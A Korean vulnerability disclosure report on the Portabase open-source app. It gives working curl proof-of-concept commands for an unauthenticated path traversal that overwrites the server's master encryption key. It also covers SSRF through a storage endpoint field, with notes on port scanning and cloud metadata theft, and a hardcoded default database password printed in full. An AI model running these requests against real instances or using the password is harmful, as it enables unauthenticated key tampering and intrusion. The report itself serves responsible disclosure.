# 취약점 분석 시나리오: Portabase/portabase

> AIBB 자동 분석 + 로컬 인스턴스 PoC 수동 확인 — 2026-07-04  
> 취약점 2종 독립 식별 | 최고 확신도 0.98  
> PoC 검증 완료: 교준님 / 책임 공개: 진행 예정

---

## 타겟 개요

| 항목 | 내용 |
|------|------|
| 레포 | Portabase/portabase |
| 버전 | Community Edition v1.21.0 |
| 언어 | TypeScript (Next.js) |
| Docker | `docker-compose.prod.yml` — 로컬 PoC 완료 |
| 제보 창구 | contact@portabase.io |

---

# 취약점 1 — Unauthenticated Arbitrary File Write via TUS Path Traversal

**CWE-22 | CVSS 9.8 Critical | PoC 확인 완료 — master_key.bin 덮어쓰기 성공**

## 공격 표면

TUS 파일 업로드 엔드포인트(`/tus/files/`)는 인증이 없다.  
업로드 완료 시 tusd가 내부 웹훅(`/api/tus/hooks`)을 발송하고,  
핸들러는 업로드 요청의 `X-File-Path` 헤더를 `path.join()` 에 그대로 넘긴다.

## 취약 코드

```typescript
// app/api/tus/hooks/route.ts:28-49
const filePath = headers["X-File-Path"]?.[0];      // ← 공격자 제어, 무검증
const newFilePath = path.join(uploadDir, filePath); // ← ../ 허용
fs.mkdirSync(path.dirname(newFilePath), {recursive: true});
fs.renameSync(oldFilePath, newFilePath);            // ← 임의 경로 파일 쓰기
```

`uploadDir = /data/private/uploads/`

## PoC — master_key.bin 덮어쓰기

```bash
# 인증 없이 두 방으로 끝

# Step 1: 업로드 자리 예약
curl -X POST http://localhost:8887/tus/files/ \
  -H "Tus-Resumable: 1.0.0" \
  -H "Upload-Length: 32" \
  -H "X-File-Path: ../keys/master_key.bin" \
  -H "X-Status: success"
# → 201 Created
# → Location: http://localhost:8887/tus/files/<id>

# Step 2: 공격자 제어 키 소재 전송
curl -X PATCH http://localhost:8887/tus/files/<id> \
  -H "Tus-Resumable: 1.0.0" \
  -H "Content-Type: application/offset+octet-stream" \
  -H "Upload-Offset: 0" \
  -H "X-File-Path: ../keys/master_key.bin" \
  -H "X-Status: success" \
  -d "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
# → 204 No Content
```

## 로컬 PoC 결과

```
# 덮어쓰기 전
47ea81f0 1032c983 0bd55706 7d571243 98fd51fd e9174173 bdd30726 ab4a023f

# 덮어쓰기 후 (docker exec portabase-app-prod od -An -tx1 /data/private/keys/master_key.bin)
41414141 41414141 41414141 41414141 41414141 41414141 41414141 41414141
```

`41` = `A` ASCII hex. 32바이트 전부 공격자 입력값으로 교체 확인.

## 경로 계산

```
path.join('/data/private/uploads/', '../keys/master_key.bin')
= /data/private/uploads/../keys/master_key.bin
= /data/private/keys/master_key.bin  ✓ (같은 ext4 볼륨 — renameSync 성공)
```

## /data/ 볼륨 구조 (공격 가능 범위)

```
/data/                     ext4 볼륨 (/dev/sdf)
└── private/
    ├── keys/
    │   ├── master_key.bin   ← AES-256-GCM 마스터 키 ★ 덮어쓰기 확인
    │   ├── server_private.pem ← RSA 2048 개인키 (동일 방법으로 교체 가능)
    │   └── server_public.pem
    └── uploads/
        └── tmp/             ← 업로드 임시 저장소 (소스)
```

## 영향

| 시나리오 | 결과 |
|----------|------|
| master_key.bin 덮어쓰기 | 기존 AES-256-GCM 암호화 데이터 **전부 복호화 불가** |
| 공격자가 쓴 키 값을 알고 있을 때 | 모든 암호화 데이터 **직접 복호화 가능** |
| server_private.pem 교체 | RSA 서명 위조, 에이전트 인증 우회 |

## 필요 권한

**없음** — 인증 불필요. 인터넷에 노출된 인스턴스에서 즉시 재현 가능.

---

# 취약점 2 — SSRF via Storage Channel Endpoint URL

**CWE-918 | CVSS ~8.5 High | 로컬 PoC 확인 완료**

## 공격 표면

스토리지 채널 S3/Azure Blob `Endpoint URL` 필드에 임의 host:port 지정 가능.  
서버가 해당 주소로 TCP+HTTP 연결 시도 (인증된 사용자 필요).

## 취약 코드

```typescript
// src/features/channel/components/storages/s3.schema.ts:4
endPointUrl: z.string().min(1)  // IP/URL 검증 없음

// src/features/channel/components/storages/s3.ts:23-31
new Minio.Client({ endPoint: config.endPointUrl, ... })  // raw user input
```

## 로컬 PoC 결과 (에러 메시지 = 포트스캔 oracle)

| Endpoint URL | Port | 결과 | 의미 |
|---|---|---|---|
| `db` | 5432 | `socket hang up` | 내부 PostgreSQL TCP 연결 성공 |
| `db` | 6379 | `ECONNREFUSED 172.18.0.2:6379` | 내부 IP 노출 |
| `app` | 3000 | `Retryable HTTP status: 500` | 내부 Next.js HTTP 응답 |
| `app` | 1080 | **`Successfully connected`** | tusd 완전 접근 — 파일 R/W 성공 |

## 영향

| 환경 | 영향 |
|------|------|
| 클라우드 (AWS/GCP) | `169.254.169.254` → IAM 크리덴셜 탈취 |
| 사내망 | VPC 내부 서비스 열람 |
| 로컬 Docker | 내부 포트스캔, 내부 IP 노출 (확인됨) |

---

# 보너스 — 하드코딩된 기본 DB 패스워드

`docker/entrypoints/app-prod-entrypoint.sh:47`:
```bash
DB_PASS="${POSTGRES_PASSWORD:-JaB6b1SUtIWYvt7srnOt}"
```

`POSTGRES_PASSWORD` 미설정 배포 시 소스코드 내 패스워드가 그대로 운영 DB에 적용.

---

# 요약

| # | 취약점 | CWE | CVSS | 인증 | 상태 |
|---|--------|-----|------|------|------|
| 1 | Path Traversal → master_key.bin 덮어쓰기 | 22 | **9.8 Critical** | **없음** | PoC 완료 |
| 2 | SSRF via S3/Azure Endpoint URL | 918 | ~8.5 High | 필요 | PoC 완료 |
| B | 하드코딩 기본 DB 패스워드 | 798 | — | — | 코드 확인 |

---

*분석·PoC: 교준님 / 책임 공개: contact@portabase.io 제보 예정*
